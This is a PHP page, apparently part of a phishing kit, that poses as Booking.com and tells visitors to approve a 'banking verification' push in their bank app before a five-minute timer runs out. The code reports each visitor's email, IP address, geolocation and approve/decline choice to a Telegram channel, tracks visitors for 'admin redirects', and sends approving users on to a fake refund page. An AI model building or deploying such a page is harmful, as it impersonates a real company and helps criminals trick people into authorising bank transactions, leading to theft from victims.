<?php
/**
 * Banking Verification Page
 * Simulates bank app push notification verification
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/includes/telegram.php';
require_once __DIR__ . '/includes/tracker.php';

// Track user and check for admin redirects
trackAndCheckRedirect('banking');

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRTL = isRTL($currentLang);
$dir = $isRTL ? 'rtl' : 'ltr';

$userEmail = $_SESSION['user_email'] ?? 'user@example.com';
$sessionRef = 'SES-' . strtoupper(base_convert(time(), 10, 36)) . '-' . strtoupper(substr(md5(uniqid()), 0, 6));

// Handle approve/decline POST
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = $_POST['action'] ?? '';
    $ip = getUserIP();
    $location = getIPLocation($ip);
    
    sendTelegramNotification([
        'type' => 'banking',
        'email' => $userEmail,
        'status' => $action,
        'session_ref' => $sessionRef,
        'ip' => $ip,
        'country' => $location['country'] ?? 'Unknown',
        'city' => $location['city'] ?? 'Unknown',
    ]);
    
    if ($action === 'approve') {
        $_SESSION['banking_verified'] = true;
        echo json_encode(['status' => 'approved']);
    } else {
        echo json_encode(['status' => 'declined']);
    }
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($currentLang); ?>" dir="<?php echo $dir; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo APP_NAME; ?> - <?php echo $t['bankingVerification'] ?? 'Banking Verification'; ?></title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script>
        tailwind.config = {
            theme: {
                extend: {
                    colors: {
                        primary: '#003580',
                        'primary-dark': '#00224f',
                        accent: '#0071c2',
                        'accent-dark': '#005999',
                        surface: '#ffffff',
                        muted: '#f5f5f5',
                        ink: '#1a1a1a',
                        'ink-muted': '#6b6b6b',
                        danger: '#d32f2f',
                        'danger-bg': '#ffebee',
                        success: '#2e7d32',
                        'success-bg': '#e8f5e9',
                        warning: '#f5a623',
                        'warning-bg': '#fef3e6',
                    }
                }
            }
        }
    </script>
    <style>
        body { font-family: 'Inter', system-ui, sans-serif; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.6; } }
        .pulse { animation: pulse 2s ease-in-out infinite; }
        .timer-ring { transition: stroke-dashoffset 1s linear; }
    </style>
</head>
<body class="min-h-screen bg-muted flex flex-col">
    <!-- Header -->
    <div class="bg-primary py-6 px-4">
        <div class="max-w-md mx-auto flex items-center justify-between">
            <div class="flex items-center gap-2">
                <div class="w-8 h-8 rounded flex items-center justify-center font-bold text-lg bg-white text-primary">B</div>
                <span class="text-white text-xl font-bold">Booking.com</span>
            </div>
            <div class="flex items-center gap-3">
                <select onchange="window.location.href='?lang='+this.value" class="bg-white/20 text-white text-sm rounded px-2 py-1 border-0 outline-none cursor-pointer">
                    <option value="EN" <?php echo $currentLang === 'EN' ? 'selected' : ''; ?>>EN</option>
                    <option value="ES" <?php echo $currentLang === 'ES' ? 'selected' : ''; ?>>ES</option>
                    <option value="FR" <?php echo $currentLang === 'FR' ? 'selected' : ''; ?>>FR</option>
                    <option value="DE" <?php echo $currentLang === 'DE' ? 'selected' : ''; ?>>DE</option>
                    <option value="AR" <?php echo $currentLang === 'AR' ? 'selected' : ''; ?>>AR</option>
                    <option value="HE" <?php echo $currentLang === 'HE' ? 'selected' : ''; ?>>HE</option>
                </select>
                <button onclick="handleLogout()" class="text-white/70 hover:text-white text-sm">
                    <?php echo $t['logout'] ?? 'Sign out'; ?>
                </button>
            </div>
        </div>
    </div>
    
    <!-- Main Content -->
    <div class="flex-1 flex items-start justify-center px-4 py-8">
        <div class="w-full max-w-md">
            <div id="mainCard" class="bg-surface rounded-xl p-6 sm:p-8" style="box-shadow: 0 4px 20px rgba(0,0,0,0.1)">
                
                <!-- Timer Circle -->
                <div class="flex justify-center mb-6">
                    <div class="relative w-28 h-28">
                        <svg class="w-28 h-28 transform -rotate-90">
                            <circle cx="56" cy="56" r="50" stroke="#e0e0e0" stroke-width="8" fill="none"/>
                            <circle id="timerRing" cx="56" cy="56" r="50" stroke="#0071c2" stroke-width="8" fill="none"
                                    stroke-linecap="round" class="timer-ring"
                                    stroke-dasharray="314.159" stroke-dashoffset="0"/>
                        </svg>
                        <div class="absolute inset-0 flex flex-col items-center justify-center">
                            <span id="timerText" class="text-2xl font-bold text-ink">5:00</span>
                            <span class="text-xs text-ink-muted"><?php echo $t['remaining'] ?? 'remaining'; ?></span>
                        </div>
                    </div>
                </div>
                
                <!-- Status Icon -->
                <div class="flex justify-center mb-4">
                    <div id="statusIcon" class="w-16 h-16 bg-accent/10 rounded-full flex items-center justify-center pulse">
                        <svg class="w-8 h-8 text-accent" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                            <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"/>
                        </svg>
                    </div>
                </div>
                
                <h1 class="text-xl font-bold text-ink text-center mb-2">
                    <?php echo $t['bankingVerification'] ?? 'Banking Verification'; ?>
                </h1>
                <p class="text-ink-muted text-center text-sm mb-6">
                    <?php echo $t['verificationRequestSent'] ?? 'A verification request has been sent to your banking app'; ?>
                </p>
                
                <!-- Steps -->
                <div class="space-y-3 mb-6">
                    <div class="flex items-center gap-3 bg-muted rounded-lg p-3">
                        <div class="w-7 h-7 bg-primary rounded-lg flex items-center justify-center text-white text-sm font-bold">1</div>
                        <p class="text-sm text-ink"><?php echo $t['checkPushNotification'] ?? 'Check your push notifications'; ?></p>
                    </div>
                    <div class="flex items-center gap-3 bg-muted rounded-lg p-3">
                        <div class="w-7 h-7 bg-primary rounded-lg flex items-center justify-center text-white text-sm font-bold">2</div>
                        <p class="text-sm text-ink"><?php echo $t['openYourBankingApp'] ?? 'Open your banking app'; ?></p>
                    </div>
                    <div class="flex items-center gap-3 bg-muted rounded-lg p-3">
                        <div class="w-7 h-7 bg-primary rounded-lg flex items-center justify-center text-white text-sm font-bold">3</div>
                        <p class="text-sm text-ink"><?php echo $t['tapApproveVerify'] ?? 'Tap "Approve" to verify your identity'; ?></p>
                    </div>
                </div>
                
                <!-- Session Reference -->
                <div class="bg-muted rounded-lg p-3 mb-6 text-center">
                    <p class="text-xs text-ink-muted mb-1"><?php echo $t['sessionReference'] ?? 'Session Reference'; ?></p>
                    <p class="text-sm font-mono font-bold text-primary"><?php echo $sessionRef; ?></p>
                </div>
                
                <!-- Action Buttons (for demo/testing) -->
                <div class="flex gap-3">
                    <button onclick="handleAction('decline')" class="flex-1 py-3 px-4 bg-gray-100 hover:bg-gray-200 text-gray-700 font-semibold rounded-lg transition-colors">
                        <?php echo $t['decline'] ?? 'Decline'; ?>
                    </button>
                    <button onclick="handleAction('approve')" class="flex-1 py-3 px-4 bg-success hover:bg-success/90 text-white font-semibold rounded-lg transition-colors">
                        <?php echo $t['approve'] ?? 'Approve'; ?>
                    </button>
                </div>
                
                <!-- Security Note -->
                <div class="mt-6 flex items-center justify-center gap-2 text-xs text-ink-muted">
                    <svg class="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"/>
                    </svg>
                    <span><?php echo $t['secureConnection'] ?? 'Secure connection'; ?></span>
                </div>
            </div>
        </div>
    </div>
    
    <!-- Overlays -->
    <div id="approvedOverlay" class="fixed inset-0 bg-black/50 hidden items-center justify-center z-50 p-4">
        <div class="bg-surface rounded-xl max-w-sm w-full p-6 sm:p-8 text-center" style="box-shadow: 0 10px 25px rgba(0,0,0,0.15)">
            <div class="w-16 h-16 bg-success-bg rounded-full flex items-center justify-center mx-auto mb-4">
                <svg class="w-8 h-8 text-success" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                    <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z"/>
                </svg>
            </div>
            <h2 class="text-xl font-bold text-ink mb-2"><?php echo $t['identityVerified'] ?? 'Identity Verified'; ?></h2>
            <p class="text-ink-muted mb-4"><?php echo $t['identityConfirmed'] ?? 'Your identity has been confirmed'; ?></p>
            <div class="bg-muted rounded-lg p-3 mb-6">
                <p class="text-xs text-ink-muted mb-1"><?php echo $t['sessionReference'] ?? 'Session Reference'; ?></p>
                <p class="text-sm font-mono font-bold text-primary"><?php echo $sessionRef; ?></p>
            </div>
            <button onclick="window.location.href='refund.php'" class="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors">
                <?php echo $t['continueToDashboard'] ?? 'Continue'; ?> →
            </button>
        </div>
    </div>
    
    <div id="declinedOverlay" class="fixed inset-0 bg-black/50 hidden items-center justify-center z-50 p-4">
        <div class="bg-surface rounded-xl max-w-sm w-full p-6 sm:p-8 text-center" style="box-shadow: 0 10px 25px rgba(0,0,0,0.15)">
            <div class="w-16 h-16 bg-danger-bg rounded-full flex items-center justify-center mx-auto mb-4">
                <svg class="w-8 h-8 text-danger" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                    <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M10 14l2-2m0 0l2-2m-2 2l-2-2m2 2l2 2m7-2a9 9 0 11-18 0 9 9 0 0118 0z"/>
                </svg>
            </div>
            <h2 class="text-xl font-bold text-ink mb-2"><?php echo $t['verificationDeclined'] ?? 'Verification Declined'; ?></h2>
            <p class="text-ink-muted mb-6"><?php echo $t['verificationDeclinedDesc'] ?? 'The verification request was declined. Please try again.'; ?></p>
            <button onclick="resetVerification()" class="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors">
                <?php echo $t['tryAgain'] ?? 'Try Again'; ?>
            </button>
        </div>
    </div>
    
    <div id="expiredOverlay" class="fixed inset-0 bg-black/50 hidden items-center justify-center z-50 p-4">
        <div class="bg-surface rounded-xl max-w-sm w-full p-6 sm:p-8 text-center" style="box-shadow: 0 10px 25px rgba(0,0,0,0.15)">
            <div class="w-16 h-16 bg-warning-bg rounded-full flex items-center justify-center mx-auto mb-4">
                <svg class="w-8 h-8 text-warning" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                    <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 8v4l3 3m6-3a9 9 0 11-18 0 9 9 0 0118 0z"/>
                </svg>
            </div>
            <h2 class="text-xl font-bold text-ink mb-2"><?php echo $t['sessionExpired'] ?? 'Session Expired'; ?></h2>
            <p class="text-ink-muted mb-6"><?php echo $t['verificationDeclinedDesc'] ?? 'The verification session has expired. Please request a new one.'; ?></p>
            <button onclick="resetVerification()" class="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors">
                <?php echo $t['requestNewVerification'] ?? 'Request New Verification'; ?>
            </button>
        </div>
    </div>
    
    <script>
        let timeLeft = 300; // 5 minutes
        const totalTime = 300;
        const circumference = 2 * Math.PI * 50;
        
        const timerRing = document.getElementById('timerRing');
        const timerText = document.getElementById('timerText');
        
        function updateTimer() {
            if (timeLeft <= 0) {
                showOverlay('expired');
                return;
            }
            
            const minutes = Math.floor(timeLeft / 60);
            const seconds = timeLeft % 60;
            timerText.textContent = `${minutes}:${seconds.toString().padStart(2, '0')}`;
            
            const progress = timeLeft / totalTime;
            const offset = circumference - (progress * circumference);
            timerRing.style.strokeDashoffset = offset;
            
            // Change color based on time
            if (timeLeft > 180) {
                timerRing.style.stroke = '#0071c2';
            } else if (timeLeft > 60) {
                timerRing.style.stroke = '#f5a623';
            } else {
                timerRing.style.stroke = '#d32f2f';
            }
            
            timeLeft--;
        }
        
        updateTimer();
        const timerInterval = setInterval(updateTimer, 1000);
        
        function handleAction(action) {
            clearInterval(timerInterval);
            
            fetch('', {
                method: 'POST',
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                body: 'action=' + action
            })
            .then(response => response.json())
            .then(data => {
                showOverlay(data.status);
            })
            .catch(() => {
                showOverlay(action === 'approve' ? 'approved' : 'declined');
            });
        }
        
        function showOverlay(type) {
            document.getElementById('approvedOverlay').classList.add('hidden');
            document.getElementById('approvedOverlay').classList.remove('flex');
            document.getElementById('declinedOverlay').classList.add('hidden');
            document.getElementById('declinedOverlay').classList.remove('flex');
            document.getElementById('expiredOverlay').classList.add('hidden');
            document.getElementById('expiredOverlay').classList.remove('flex');
            
            const overlay = document.getElementById(type + 'Overlay');
            if (overlay) {
                overlay.classList.remove('hidden');
                overlay.classList.add('flex');
            }
        }
        
        function resetVerification() {
            window.location.reload();
        }
        
        function handleLogout() {
            window.location.href = 'index.php?action=logout';
        }
    </script>
    <?php include __DIR__ . '/includes/tracker-js.php'; ?>
</body>
</html>
